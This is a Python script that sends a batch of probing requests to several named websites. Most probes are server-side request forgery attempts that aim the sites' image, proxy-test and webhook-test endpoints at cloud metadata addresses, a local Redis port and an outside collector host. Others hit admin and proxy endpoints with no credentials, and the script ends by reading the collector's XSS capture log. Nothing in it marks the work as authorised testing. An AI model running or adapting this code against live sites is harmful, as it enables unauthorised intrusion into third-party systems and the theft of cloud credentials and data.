#!/usr/bin/env python3
import json, time, urllib.request, urllib.error, ssl

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
HUB = "http://176.53.158.34"


def call(method, url, headers=None, body=None, timeout=25):
    h = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    if headers:
        h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
        h.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        b = r.read(300000)
        code = r.status
        hd = dict(r.headers)
    except urllib.error.HTTPError as e:
        code = e.code
        hd = dict(e.headers or {})
        try:
            b = e.read(300000)
        except Exception:
            b = b""
    except Exception as e:
        return {"method": method, "url": url, "code": 0, "dt": round(time.time() - t, 2), "err": str(e)[:200]}
    return {"method": method, "url": url, "code": code, "dt": round(time.time() - t, 2),
            "ct": hd.get("Content-Type", ""), "retry_after": hd.get("Retry-After", ""),
            "len": len(b), "body": b[:700].decode("utf-8", "replace")}


RG = "https://richguyone.com"
ORIGIN = {"Origin": "https://richguyone.com", "Referer": "https://richguyone.com/"}
GH = "https://g.hotkey.top"

probes = [
    ("A1", "GET", RG + "/", None, None, 30),
    ("A2", "GET", RG + "/_next/image?url=https%3A%2F%2Frichguyone.com%2Frichguy-logo.png&w=64&q=75", None, None, 25),
    ("A3", "GET", RG + "/_next/image?url=http%3A%2F%2F176.53.158.34%2Fapi%2Fx%2F245569-nimg&w=64&q=75", None, None, 25),
    ("A4", "GET", RG + "/_next/image?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F&w=64&q=75", None, None, 25),
    ("A5", "GET", RG + "/_next/image?url=http%3A%2F%2F127.0.0.1%3A6379%2F&w=64&q=75", None, None, 25),
    ("A6", "GET", RG + "/api/kvtgemeni/google/status?taskId=1", ORIGIN, None, 25),
    ("A7", "POST", RG + "/api/kvtgemeni/google/proxy-test", ORIGIN,
     json.dumps({"taskId": 1, "protocol": "http", "proxyUrl": "http://176.53.158.34:80"}), 25),
    ("A8", "POST", RG + "/api/kvtgemeni/google/proxy-test", ORIGIN,
     json.dumps({"taskId": 1, "protocol": "http", "proxyUrl": "http://169.254.169.254:80"}), 25),
    ("A9", "POST", RG + "/api/kvtgemeni/google/webhook-test", ORIGIN,
     json.dumps({"taskId": 1, "platform": "custom", "webhookUrl": HUB + "/api/x/245569-wh",
                 "chatId": "1", "secret": "", "keyword": ""}), 25),
    ("A10", "POST", RG + "/api/kvtgemeni/google/webhook-test", ORIGIN,
     json.dumps({"taskId": 1, "platform": "custom", "webhookUrl": "http://169.254.169.254/latest/meta-data/",
                 "chatId": "1", "secret": "", "keyword": ""}), 25),
    ("A11", "POST", RG + "/api/kvtgemeni/google/webhook-test", ORIGIN,
     json.dumps({"taskId": 1, "platform": "telegram", "webhookUrl": HUB + "/api/x/245569-wh-tg",
                 "chatId": "1", "secret": "", "keyword": ""}), 25),
    ("A12", "POST", RG + "/api/kvtgemeni/google/webhook-test", ORIGIN,
     json.dumps({"taskId": "kvtgemeni", "platform": "custom", "webhookUrl": HUB + "/api/x/245569-wh-kv",
                 "chatId": "1", "secret": "", "keyword": ""}), 25),
    ("B1", "GET", GH + "/", None, None, 20),
    ("B2", "GET", GH + "/api/auth/google/url", None, None, 20),
    ("B3", "GET", GH + "/api/proxies", None, None, 20),
    ("B4", "GET", GH + "/api/webhook-settings", None, None, 20),
    ("B5", "POST", GH + "/api/proxies/check", None,
     json.dumps({"url": HUB + "/api/x/245569-ghp", "proxyUrl": HUB + ":80"}), 20),
    ("B6", "POST", GH + "/api/gemini-test", None, json.dumps({}), 20),
    ("B7", "GET", GH + "/api/upload-settings", None, None, 20),
    ("B8", "POST", GH + "/api/upload-settings/test", None, json.dumps({"url": HUB + "/api/x/245569-uptest"}), 20),
    ("D1", "GET", "https://1keys.ai/api/auth/me", None, None, 20),
    ("D2", "GET", "https://1keys.ai/api/user/oauth/url", None, None, 20),
    ("D3", "GET", "https://1keys.ai/api/admin/proxies", None, None, 20),
]

out = []
for tag, m, u, h, b, to in probes:
    r = call(m, u, h, b, to)
    r["tag"] = tag
    out.append(r)
    print(json.dumps(r, ensure_ascii=False), flush=True)
    time.sleep(1.0)

time.sleep(6)
r = call("GET", HUB + "/xss/admin", None, None, 20)
print("HUBADMIN " + json.dumps(r, ensure_ascii=False), flush=True)
print("DONE", len(out), flush=True)
